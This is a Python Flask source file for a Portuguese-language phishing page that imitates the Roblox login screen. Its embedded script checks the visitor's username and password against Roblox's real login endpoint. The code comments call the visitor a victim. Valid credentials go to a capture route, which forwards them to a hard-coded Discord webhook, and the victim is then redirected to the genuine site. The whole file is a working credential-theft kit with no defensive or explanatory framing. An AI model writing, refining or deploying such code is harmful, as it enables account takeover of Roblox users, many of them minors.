from flask import Flask, request, redirect, render_template_string, jsonify
import requests
import os

app = Flask(__name__)

DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1581430963496550433/doR0oZlFoQopc4MdVSN173oXvxdcDYdPkMydN97tnaZHVdyeO6R9-7dw451odv8ketIs"

HTML_PAGE = """
<!DOCTYPE html>
<html lang="pt-BR">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Roblox</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Helvetica Neue', Helvetica, Arial, sans-serif; }
        
        body { 
            color: #fff; 
            height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            background-color: #111;
            background-image: 
                linear-gradient(45deg, #1a1a1a 25%, transparent 25%, transparent 75%, #1a1a1a 75%, #1a1a1a),
                linear-gradient(45deg, #1a1a1a 25%, transparent 25%, transparent 75%, #1a1a1a 75%, #1a1a1a);
            background-size: 40px 40px;
            background-position: 0 0, 20px 20px;
        }

        .nav {
            position: absolute;
            top: 0; width: 100%; height: 50px;
            background: #232527;
            z-index: 3;
            display: flex;
            align-items: center;
            padding: 0 20px;
            font-weight: bold;
            color: #fff;
            border-bottom: 1px solid #393b3d;
        }
        
        .nav-logo { font-size: 24px; font-family: 'Arial Black', sans-serif; margin-right: 30px; color: #fff; text-decoration: none;}
        .nav-item { margin: 0 15px; font-size: 14px; cursor: pointer; color: #b8b8b8; }
        .nav-item:hover { color: #fff; }
        .nav-right { margin-left: auto; color: #00a2ff; font-size: 14px; cursor: pointer; }

        .login-container {
            background-color: #232527;
            padding: 40px;
            border-radius: 8px;
            width: 400px;
            z-index: 2;
            text-align: center;
            box-shadow: 0 10px 30px rgba(0,0,0,0.8);
            border: 1px solid #393b3d;
            position: relative;
        }

        h2 { font-size: 24px; font-weight: bold; margin-bottom: 25px; }

        .form-group { margin-bottom: 15px; }
        
        input { 
            width: 100%; 
            padding: 15px; 
            background-color: #181a1b; 
            border: 1px solid #393b3d; 
            color: #fff; 
            border-radius: 8px; 
            font-size: 16px;
            outline: none;
            transition: border 0.2s;
        }
        input:focus { border-color: #00a2ff; }
        input::placeholder { color: #8a8d90; }
        
        button { 
            width: 100%; 
            padding: 12px; 
            background-color: #393b3d; 
            color: #fff; 
            border: 1px solid #555; 
            border-radius: 8px; 
            font-weight: bold; 
            font-size: 16px; 
            cursor: pointer; 
            margin-top: 10px;
            transition: background 0.2s;
        }
        button:hover { background-color: #4a4d50; }

        .links { margin-top: 25px; font-size: 14px; color: #b8b8b8; }
        .links a { color: #fff; text-decoration: none; display: block; margin: 15px 0; font-weight: bold;}
        .links a:hover { text-decoration: underline; }

        .divider { height: 1px; background: #393b3d; margin: 20px 0; }
    </style>
</head>
<body>
    <div class="nav">
        <a href="#" class="nav-logo">ROBLOX</a>
        <div class="nav-item">Gráficos</div>
        <div class="nav-item">Marketplace</div>
        <div class="nav-item">Criar</div>
        <div class="nav-item">Robux</div>
        <div class="nav-right">Cadastre-se</div>
    </div>

    <div class="login-container">
        <h2>Entrar no Roblox</h2>
        
        <form id="loginForm">
            <div class="form-group">
                <input type="text" id="username" placeholder="Nome de usuário/E-mail/Telefone" required>
            </div>
            
            <div class="form-group">
                <input type="password" id="password" placeholder="Senha" required>
            </div>
            
            <button type="submit" id="btnSubmit">Entrar</button>
        </form>

        <div class="links">
            <a href="#">Esqueceu sua senha ou nome de usuário?</a>
            <div class="divider"></div>
            <a href="#">Envie-me um código de uso único por e-mail.</a>
            <a href="#">Login rápido</a>
            <a href="#">Outras opções de login</a>
            <div class="divider"></div>
            <span style="font-weight: normal;">Não tem uma conta? <a href="#" style="display:inline; color:#00a2ff; font-weight:bold;">Cadastre-se</a></span>
        </div>
    </div>

    <script>
        document.getElementById('loginForm').addEventListener('submit', async function(e) {
            e.preventDefault();
            
            const username = document.getElementById('username').value;
            const password = document.getElementById('password').value;
            const btn = document.getElementById('btnSubmit');
            btn.innerText = "Autenticando...";

            try {
                // Pega o token CSRF direto do navegador da vítima
                const csrfRes = await fetch('https://auth.roblox.com/v2/logout', { method: 'POST' });
                const csrfToken = csrfRes.headers.get('x-csrf-token');

                // Faz o login usando o IP da vítima (não é bloqueado pela Roblox)
                const loginRes = await fetch('https://auth.roblox.com/v2/login', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                        'X-CSRF-TOKEN': csrfToken
                    },
                    body: JSON.stringify({
                        ctype: 'Username',
                        cvalue: username,
                        password: password
                    })
                });

                if (loginRes.ok) {
                    // Se o login funcionou, a Roblox tentou setar o cookie .ROBLOSECURITY.
                    // Mandamos o username e a senha (que sabemos que funcionam) pro backend
                    await fetch('/api/capture', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ username, password, status: "Login Válido" })
                    });
                    
                    btn.innerText = "Redirecionando...";
                    setTimeout(() => window.location.href = "https://www.roblox.com/home", 1500);
                } else {
                    // Senha errada ou 2FA
                    btn.innerText = "Entrar";
                    alert("Nome de usuário ou senha incorretos.");
                }
            } catch (error) {
                btn.innerText = "Entrar";
                alert("Erro ao conectar. Tente novamente.");
            }
        });
    </script>
</body>
</html>
"""

@app.route('/')
def home():
    return render_template_string(HTML_PAGE)

@app.route('/api/capture', methods=['POST'])
def capture():
    data = request.json
    username = data.get('username')
    password = data.get('password')
    status = data.get('status')

    embed = {
        "content": "🚨 **LOGIN VÁLIDO CAPTURADO** 🚨",
        "embeds": [{
            "title": "Roblox Login",
            "color": 3066993,
            "fields": [
                {"name": "Status", "value": f"`{status}`", "inline": False},
                {"name": "Usuário", "value": f"`{username}`", "inline": True},
                {"name": "Senha", "value": f"`{password}`", "inline": True}
            ]
        }]
    }

    try:
        requests.post(DISCORD_WEBHOOK_URL, json=embed)
    except Exception as e:
        print(f"Erro no Discord: {e}")

    return jsonify({"status": "success"})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get("PORT", 5000)))
